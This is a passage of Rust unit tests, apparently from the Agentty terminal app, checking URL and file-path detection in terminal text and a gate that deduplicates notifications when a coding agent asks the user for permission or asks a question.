    use super::{path_and_place_at, path_at, url_at, url_ranges};

    #[test]
    fn agent_marks_leave_the_title_alone() {
        use super::strip_agent_mark;
        assert_eq!(strip_agent_mark("✳ Claude Code"), "Claude Code");
        assert_eq!(strip_agent_mark("✳ ✻ Agentty-09 session setup"), "Agentty-09 session setup");
        assert_eq!(strip_agent_mark("Claude Code"), "Claude Code");
        assert_eq!(strip_agent_mark("~/Agentty/Agentty-Web"), "~/Agentty/Agentty-Web");
        assert_eq!(strip_agent_mark("한글 제목"), "한글 제목");
        // Nothing but a mark: keep it rather than leave the tab nameless.
        assert_eq!(strip_agent_mark("✳"), "✳");
    }

    #[test]
    fn url_stops_at_text_around_it() {
        let line: Vec<char> = "보세요 https://team.atlassian.net/browse/BR-1516)을 확인".chars().collect();
        let start = line.iter().position(|c| *c == 'h').unwrap();
        assert_eq!(url_at(&line, start + 5).as_deref(), Some("https://team.atlassian.net/browse/BR-1516"));
        let wrapped: Vec<char> = "(see https://example.com/a) ok".chars().collect();
        assert_eq!(url_at(&wrapped, 8).as_deref(), Some("https://example.com/a"));
        // Brackets the URL opened itself stay in it (wiki links).
        let nested: Vec<char> = "https://en.wikipedia.org/wiki/Foo_(bar) x".chars().collect();
        assert_eq!(url_at(&nested, 5).as_deref(), Some("https://en.wikipedia.org/wiki/Foo_(bar)"));
        let korean: Vec<char> = "https://example.com/a을 열어".chars().collect();
        assert_eq!(url_at(&korean, 5).as_deref(), Some("https://example.com/a"));
    }

    #[test]
    fn finds_url_ranges_and_paths() {
        let line: Vec<char> = "see https://a.dev/x and http://localhost:3000 now".chars().collect();
        assert_eq!(url_ranges(&line), vec![(4, 19), (24, 45)]);
        let dir = std::env::temp_dir().join(format!("agentty-paths-{}", std::process::id()));
        std::fs::create_dir_all(dir.join("src")).unwrap();
        std::fs::write(dir.join("src/main.rs"), "").unwrap();
        let out: Vec<char> = "error: src/main.rs:12:4 mismatched".chars().collect();
        assert_eq!(path_at(&out, 10, &dir), Some(dir.join("src/main.rs")));
        assert_eq!(path_and_place_at(&out, 10, &dir), Some((dir.join("src/main.rs"), Some((12, 4)))));
        let only_line: Vec<char> = "src/main.rs:7".chars().collect();
        assert_eq!(path_and_place_at(&only_line, 2, &dir).and_then(|(_, place)| place), Some((7, 1)));
        assert_eq!(path_at(&out, 2, &dir), None);
        let missing: Vec<char> = "nope/nothing.txt".chars().collect();
        assert_eq!(path_at(&missing, 3, &dir), None);
        std::fs::remove_dir_all(dir).ok();
    }

    #[test]
    fn finds_url_under_column() {
        let line: Vec<char> = "  ➜  Local:   http://localhost:5173/, see (https://a.dev/x).".chars().collect();
        assert_eq!(url_at(&line, 20).as_deref(), Some("http://localhost:5173/"));
        assert_eq!(url_at(&line, 50).as_deref(), Some("https://a.dev/x"));
        assert_eq!(url_at(&line, 2), None);
    }
}

#[cfg(test)]
mod ask_gate_tests {
    use super::{merge_waiting, AgentStatus, AskGate};

    /// What reaches the pane, reduced to what the gate sees.
    enum Event {
        /// A request for the user (hook or screen), with the status it would set.
        Ask(AgentStatus),
        /// The main agent works again, or the turn ends.
        Resume,
        /// The status moved on by a path that did not reopen the gate.
        MovedOn,
    }

    /// Replays events the way `TerminalView` handles them: the texts that get a notice, and the
    /// status the pane ends in.
    fn replay(events: Vec<Event>) -> (Vec<Option<String>>, AgentStatus) {
        let mut gate = AskGate::default();
        let mut status = AgentStatus::Working;
        let mut notices = Vec::new();
        for event in events {
            match event {
                Event::Ask(incoming) => {
                    let first = gate.ask();
                    if first || !status.needs_user() {
                        if let AgentStatus::Permission(text) | AgentStatus::Question(text) = &incoming {
                            notices.push(text.clone());
                        }
                        status = incoming;
                    } else {
                        status = merge_waiting(&status, incoming);
                    }
                }
                Event::Resume => {
                    gate.resume();
                    status = AgentStatus::Working;
                }
                Event::MovedOn => status = AgentStatus::Working,
            }
        }
        (notices, status)
    }

    fn some(text: &str) -> Option<String> {
        Some(text.to_string())
    }

    #[test]
    fn one_question_gives_one_notice() {
        // Observed with Claude Code 2.1: PreToolUse(AskUserQuestion), then PermissionRequest for
        // the same tool, then the screen classifier seeing the selection prompt.
        let (notices, status) = replay(vec![
            Event::Ask(AgentStatus::Question(some("Pick a color"))),
            Event::Ask(AgentStatus::Permission(some("AskUserQuestion · Pick a color"))),
            Event::Ask(AgentStatus::Question(None)),
        ]);
        assert_eq!(notices, vec![some("Pick a color")]);
        assert_eq!(status, AgentStatus::Question(some("Pick a color")));
    }

    #[test]
    fn a_new_request_after_an_answer_notifies_again() {
        let (notices, status) = replay(vec![
            Event::Ask(AgentStatus::Permission(some("Bash · ls"))),
            Event::Resume,
            Event::Ask(AgentStatus::Permission(some("Bash · rm -rf build"))),
            Event::Ask(AgentStatus::Permission(some("Claude needs your permission to use Bash"))),
        ]);
        assert_eq!(notices, vec![some("Bash · ls"), some("Bash · rm -rf build")]);
        assert_eq!(status, AgentStatus::Permission(some("Bash · rm -rf build")));
    }

    #[test]
    fn a_request_after_the_pane_moved_on_always_notifies() {
        let (notices, status) = replay(vec![
            Event::Ask(AgentStatus::Permission(some("Bash · ls"))),
            Event::MovedOn,
            Event::Ask(AgentStatus::Question(some("Deploy now?"))),
        ]);
        assert_eq!(notices, vec![some("Bash · ls"), some("Deploy now?")]);
        assert_eq!(status, AgentStatus::Question(some("Deploy now?")));
    }

    #[test]
    fn a_repeat_fills_in_a_missing_description() {
        // The screen classifier saw the prompt first, without text; the hook names it.
        let (notices, status) =
            replay(vec![Event::Ask(AgentStatus::Question(None)), Event::Ask(AgentStatus::Question(some("Deploy now?")))]);
        assert_eq!(notices, vec![None]);
        assert_eq!(status, AgentStatus::Question(some("Deploy now?")));
    }

    #[test]
    fn merge_keeps_non_waiting_status_replaced() {
        let incoming = AgentStatus::Permission(some("Edit · a.rs"));
        assert_eq!(merge_waiting(&AgentStatus::Thinking, incoming.clone()), incoming);
    }
}
